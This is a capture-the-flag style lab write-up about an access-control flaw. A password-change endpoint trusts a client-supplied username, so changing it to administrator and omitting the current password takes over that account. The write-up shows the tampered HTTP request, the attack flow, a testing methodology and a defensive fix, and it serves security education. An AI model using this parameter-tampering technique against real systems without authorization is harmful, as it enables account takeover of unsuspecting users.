## Overview

This lab demonstrates a **business logic vulnerability caused by weak isolation on a dual-use endpoint**.

The application makes a flawed assumption about the user's privilege level based on user-controlled input.

A password-change endpoint is intended to serve the current user, but it also accepts a `username` parameter. Because the application does not properly enforce that the supplied username belongs to the authenticated user, the endpoint can be abused to change another user's password.

This allows access to arbitrary users' accounts.

### Goal

- Access the `administrator` account.
    
- Access the admin panel.
    
- Delete the user `carlos`.
    

### Credentials

```text
Username: wiener
Password: peter
```

---

## Initial Recon

After logging in as `wiener`, I inspected the:

```text
/my-account
```

page.

The account management functionality included a password-change form containing:

```text
Username
Current password
New password
Confirm new password
```

This immediately identified a potentially interesting endpoint because the username was submitted as a parameter instead of being derived exclusively from the authenticated session.

---

## Normal Password Change

The normal request was:

```http
POST /my-account/change-password HTTP/2

csrf=<csrf-token>&
username=wiener&
current-password=123&
new-password-1=123&
new-password-2=123
```

The server returned:

```text
Password changed successfully!
```

This confirmed that the endpoint was responsible for changing the password associated with the supplied username.

---

## Testing User-Controlled Parameters

The interesting parameters were:

```text
username=wiener
current-password=123
```

The application appeared to assume that:

```text
username = currently authenticated user
```

However, this assumption should not be trusted.

I changed:

```text
username=wiener
```

to:

```text
username=administrator
```

and removed:

```text
current-password=123
```

The resulting request was conceptually:

```http
POST /my-account/change-password HTTP/2

csrf=<valid-token>&
username=administrator&
new-password-1=<new-password>&
new-password-2=<new-password>
```

---

## Vulnerable Behavior

The server responded:

```text
HTTP/2 200 OK
```

and:

```text
Password changed successfully!
```

even though:

```text
current-password
```

was completely omitted.

This was the critical observation.

The application failed to enforce the password verification requirement for the targeted account.

---

## Root Cause

The vulnerability exists because the endpoint is **dual-use**.

The same endpoint is intended to handle password changes, but it relies on a user-controlled parameter:

```text
username
```

to determine which account should be modified.

The application should have enforced an authorization relationship such as:

```text
authenticated_user == requested_username
```

or required an appropriate administrative authorization check before allowing another user's password to be changed.

Instead, the application effectively trusted:

```text
username=administrator
```

and did not properly validate the privileges required to modify that account.

---

## Why This Is Called a Dual-Use Endpoint

A **dual-use endpoint** is an endpoint that can perform an operation in more than one security context.

For example:

```text
/my-account/change-password
```

could potentially be used for:

```text
Normal user
    ↓
Change own password
```

and:

```text
Administrator
    ↓
Change another user's password
```

Both operations may use the same endpoint, but they require different authorization rules.

The vulnerability occurs when the application fails to properly distinguish these contexts.

---

## Exploitation

The attack flow was:

```text
1. Log in as wiener
       ↓
2. Open /my-account
       ↓
3. Identify /my-account/change-password
       ↓
4. Observe username parameter
       ↓
5. Remove current-password
       ↓
6. Change username=wiener
       to username=administrator
       ↓
7. Submit the request
       ↓
8. Password changed successfully
       ↓
9. Log in as administrator
       ↓
10. Access /admin
       ↓
11. Delete carlos
```

The lab was successfully solved after deleting:

```text
carlos
```

from the admin panel.

---

## Vulnerable Request Pattern

The important difference was:

### Intended request

```text
username=wiener
current-password=<wiener's password>
```

### Malicious request

```text
username=administrator
current-password=<omitted>
```

The server still processed the operation.

---

## Security Model

The application should have enforced something similar to:

```text
Authenticated user
        ↓
Is requested username the same user?
        ↓
YES
        ↓
Require current password
        ↓
Change password
```

For administrative password changes:

```text
Authenticated user
        ↓
Is user authorized to modify another account?
        ↓
YES
        ↓
Allow administrative password change
```

Instead, the vulnerable implementation effectively behaved like:

```text
username supplied by client
        ↓
Find account
        ↓
Change password
```

This breaks the isolation between accounts.

---

## Important Testing Technique

Whenever you find an endpoint containing an account identifier such as:

```text
username
userId
accountId
email
profileId
```

ask:

```text
Can I change this identifier?
```

Then test whether the server verifies that the authenticated user is actually authorized to operate on the targeted account.

For account-management functionality, useful tests include:

```text
username=wiener
username=administrator
username=carlos
```

while observing whether authorization is enforced.

---

## Key Observations

### 1. The endpoint accepted a target username

```text
username=wiener
```

was explicitly supplied by the client.

This is an important attack surface.

### 2. Current-password validation was missing

Removing:

```text
current-password
```

still resulted in:

```text
Password changed successfully!
```

This demonstrated insufficient server-side validation.

### 3. The username was not properly bound to the session

The authenticated user was:

```text
wiener
```

but the requested target became:

```text
administrator
```

without the server rejecting the operation.

### 4. The impact was account takeover

Once the administrator's password was changed, it became possible to authenticate as:

```text
administrator
```

and access the admin functionality.

---

## Methodology

When testing account-management endpoints:

```text
1. Identify endpoints that modify account data.
2. List all client-controlled parameters.
3. Identify account identifiers.
4. Determine which values should come from the session.
5. Remove supposedly required parameters.
6. Change user/account identifiers.
7. Test access to another user's resources.
8. Check whether authorization is enforced server-side.
9. Confirm impact through the resulting account access.
```

---

## What Should Be Tested

For a password-change endpoint, test:

```text
Username
Current password
New password
Confirm password
CSRF token
```

Especially investigate:

```text
username
userId
accountId
```

because these parameters can potentially create an **IDOR-like authorization problem** when they are not properly bound to the authenticated account.

---

## Defensive Fix

The server should not trust the username supplied by the client for a normal self-service password change.

Instead:

```text
authenticated session
        ↓
identify current user server-side
        ↓
require current password
        ↓
validate new password
        ↓
change authenticated user's password
```

If administrators need to change other users' passwords, that should be implemented as a separate privileged operation with explicit authorization checks.

---

## Vulnerability Classification

**Category:** Business Logic / Access Control  
**Type:** Weak isolation on dual-use endpoint  
**Root Cause:** Trusting user-controlled account identifier and insufficient authorization validation  
**Impact:** Account takeover / unauthorized password modification  
**Affected functionality:** Password change / account management

---

## Key Takeaway

> **Never trust a client-supplied username to determine which account a sensitive operation applies to.**

For sensitive account-management endpoints, always ask:

```text
Who is authenticated?
        +
Which account is being modified?
        +
Who is allowed to modify that account?
        +
Does the server actually enforce this relationship?
```

The critical lesson from this lab is that **authentication does not automatically provide authorization to operate on arbitrary accounts**.